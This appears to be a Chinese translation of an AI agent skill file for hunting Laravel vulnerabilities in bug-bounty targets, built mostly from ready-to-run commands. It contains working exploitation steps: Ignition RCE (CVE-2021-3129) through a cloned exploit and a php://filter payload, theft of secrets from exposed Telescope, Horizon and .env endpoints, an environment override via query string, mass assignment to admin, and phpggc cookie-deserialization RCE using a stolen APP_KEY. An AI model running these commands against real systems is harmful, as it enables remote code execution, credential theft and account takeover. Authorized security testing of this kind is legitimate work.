---
name: hunt-laravel
description: Hunt Laravel specific vulnerabilities — Debug mode leakage (APP_DEBUG=true exposes full stack trace + env vars), Laravel Telescope/Horizon dashboard unauthorized access, Ignition RCE (CVE-2021-3129), Signed URL manipulation, Queue Worker abuse, mass assignment via Eloquent, deserialization via cookies, .env file exposure. Use when target runs Laravel (PHP) — detected via X-Powered-By, Laravel session cookies, or /storage/ paths.
sources: hackerone_public, cve_database
report_count: 3
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-laravel/SKILL.md](../../../../skills/hunt-laravel/SKILL.md)

# HUNT-LARAVEL —— Laravel 特有漏洞

## 皇冠明珠目标

生产环境启用 Laravel 调试模式 = 通过 Ignition（CVE-2021-3129）立即实现 RCE。

**最高价值发现项：**

- **Ignition RCE（CVE-2021-3129）** —— `APP_DEBUG=true` + Laravel < 8.4.2 → 无需认证的 `/_ignition/execute-solution` RCE
- **Telescope 仪表盘** —— `/telescope` 暴露完整请求/响应日志、数据库查询、Redis 命令、计划任务、环境变量
- **Horizon 仪表盘** —— `/horizon` 暴露队列任务详情、包含完整 payload 的失败任务（可能包含 API 密钥、PII）
- **签名 URL 操纵** —— 如果 `URL::signedRoute` 校验了错误的参数 → 绕过签名 URL → 未授权操作
- **.env 暴露** —— `APP_KEY` 泄露 → 解密所有加密 cookie → 伪造会话 → ATO

---

## 阶段 1 —— Laravel 指纹识别

```bash
# Laravel-specific indicators
curl -sI https://$TARGET/ | grep -i "laravel_session\|x-powered-by.*php"
curl -s https://$TARGET/ | grep -i "laravel\|Illuminate\|csrf-token"

# Common Laravel paths
for path in /storage /public /resources "/vendor/laravel" "/.env" "/artisan"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" != "404" ] && echo "$path: $STATUS"
done

# Check error page (trigger 404)
curl -s "https://$TARGET/definitely-does-not-exist-xyz" | grep -i "laravel\|Whoops\|Ignition\|symfony"
```

---

## 阶段 2 —— 调试模式与 Ignition RCE（CVE-2021-3129）

```bash
# Step 1: Check if debug mode is enabled (Whoops error page)
curl -s "https://$TARGET/nonexistent" | grep -i "Whoops\|APP_DEBUG\|Ignition"

# If Whoops/Ignition is visible → debug mode ON → test CVE-2021-3129

# Step 2: Check Ignition endpoint
curl -s "https://$TARGET/_ignition/health-check" | head -5

# Step 3: CVE-2021-3129 — Laravel < 8.4.2 RCE via log file manipulation
# (Requires debug mode + writable storage/logs)
# Tool: ambionics/laravel-ignition-rce
git clone https://github.com/ambionics/laravel-ignition-rce /tmp/laravel-rce
php /tmp/laravel-rce/exploit.php https://$TARGET "id"

# Manual test — send solution request
curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{
    "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
    "parameters": {
      "variableName": "x",
      "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
    }
  }'
```

---

## 阶段 3 —— Laravel Telescope 与 Horizon

```bash
# Telescope — request/response logs, DB queries, jobs, cache, events
curl -s "https://$TARGET/telescope" | grep -i "telescope\|laravel"
curl -s "https://$TARGET/telescope/api/requests" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://$TARGET/telescope/api/commands" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/redis" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/environment" | python3 -m json.tool 2>/dev/null | head -50

# Horizon — queue worker dashboard
curl -s "https://$TARGET/horizon" | grep -i "horizon\|laravel"
curl -s "https://$TARGET/horizon/api/stats" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/horizon/api/jobs/failed" | python3 -m json.tool 2>/dev/null | head -50
# Failed job payloads often contain full request data including auth tokens

# Common paths
for path in /telescope /telescope/requests /telescope/api /horizon /horizon/api/stats; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" = "200" ] && echo "[+] ACCESSIBLE: $TARGET$path"
done
```

---

## 阶段 4 —— .env 文件与 APP_KEY 暴露

```bash
# Direct .env access
curl -s "https://$TARGET/.env" | grep -i "APP_KEY\|DB_PASSWORD\|SECRET\|KEY"
curl -s "https://$TARGET/.env.production"
curl -s "https://$TARGET/.env.backup"
curl -s "https://$TARGET/.env.local"

# If APP_KEY found:
APP_KEY="base64:XXXXXXX"
echo "APP_KEY=$APP_KEY"
# → Can decrypt all Laravel encrypted cookies
# → Can forge session cookies → ATO for any user

# Also check
curl -s "https://$TARGET/storage/logs/laravel.log" | tail -100 | grep -i "exception\|error\|key\|password"
```

---

## 阶段 4b —— 通过查询参数覆盖环境配置（CVE-2024-52301）

当 `register_argc_argv=On`（php.ini）时，Laravel 将查询字符串解析为 CLI 参数，因此 `?--env=` 可以通过 HTTP 覆盖 `APP_ENV` -> 将应用切换为 `local`/`testing` 配置（调试开启、预置凭据、更弱的守卫）。

```bash
curl -s "https://$TARGET/?--env=local"          # force debug/local config
curl -s "https://$TARGET/login?--env=testing"    # swap to testing DB/config
# Confirm: debug/Whoops page or a different env banner. Fixed 11.31.0 / 10.48.23 / 9.52.17.
```

## 阶段 5 —— 签名 URL 操纵

```bash
# Laravel signed URLs contain signature param: ?signature=HASH
# Find signed URL endpoints
cat recon/$TARGET/urls.txt | grep "signature="

# Test: modify a non-signature parameter — should fail validation
SIGNED_URL="https://$TARGET/unsubscribe?user=123&email=test@test.com&signature=VALID_SIG"

# Modify user ID → should fail if properly signed
curl -s "${SIGNED_URL/user=123/user=999}"

# Test signature bypass: remove signature entirely
curl -s "${SIGNED_URL/&signature=VALID_SIG/}"

# Test: does the app validate ALL parameters or just some?
curl -s "${SIGNED_URL}&extra=malicious"
```

---

## 阶段 6 —— 通过 Eloquent 的批量赋值

```bash
# Laravel Eloquent ORM — if model uses $guarded=[] or $fillable=[] improperly
# Test: add extra fields to update/create requests

# Profile update
curl -s -X POST "https://$TARGET/api/profile" \
  -H "Cookie: laravel_session=SESSION" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "email": "test@test.com", "is_admin": true, "role": "admin"}'

# Registration
curl -s -X POST "https://$TARGET/api/register" \
  -H "Content-Type: application/json" \
  -d '{"name": "Test", "email": "test@new.com", "password": "test123", "verified": true, "admin": 1}'
```

---

## 阶段 7 —— Laravel Cookie 反序列化

```bash
# If APP_KEY is known, forge a session cookie with malicious serialized payload
# Uses phpggc gadget chains

# Get the app key
APP_KEY=$(curl -s "https://$TARGET/.env" | grep "^APP_KEY=" | cut -d= -f2)

# Generate payload with phpggc
php phpggc Laravel/RCE5 system 'id' | base64

# Sign the cookie with the app key using laravel-cookie-forge script
# python3 laravel_cookie_forge.py --key "$APP_KEY" --payload "PHPGGC_PAYLOAD"
```

---

## 利用链表

| Laravel 发现项        | 链接到                              | 影响                |
| --------------------- | ----------------------------------- | ------------------- |
| 调试模式开启          | CVE-2021-3129 Ignition RCE          | Critical RCE        |
| Telescope 可访问      | 读取 API 密钥、数据库查询、环境变量 | High - 凭据窃取     |
| Horizon 可访问        | 读取失败任务的 payload              | High - PII/令牌外泄 |
| .env 暴露且含 APP_KEY | 伪造会话 cookie → ATO               | Critical ATO        |
| 签名 URL 绕过         | 未授权操作（取消订阅任意用户等）    | Medium-High         |
| 批量赋值              | 设置 is_admin=true → 权限提升       | Critical            |

---

## 验证

✅ Ignition RCE：响应中返回 `id` 命令输出
✅ Telescope：API 响应包含带凭据或用户令牌的数据库查询
✅ APP_KEY：伪造的会话 cookie 被接受，返回另一用户的资料
✅ 批量赋值：`is_admin: true` 被接受，账户现在拥有管理员权限

**严重等级：**

- Ignition RCE：Critical
- 含敏感数据的 Telescope/Horizon：High
- 含 APP_KEY 的 .env：Critical
- 批量赋值为管理员：Critical
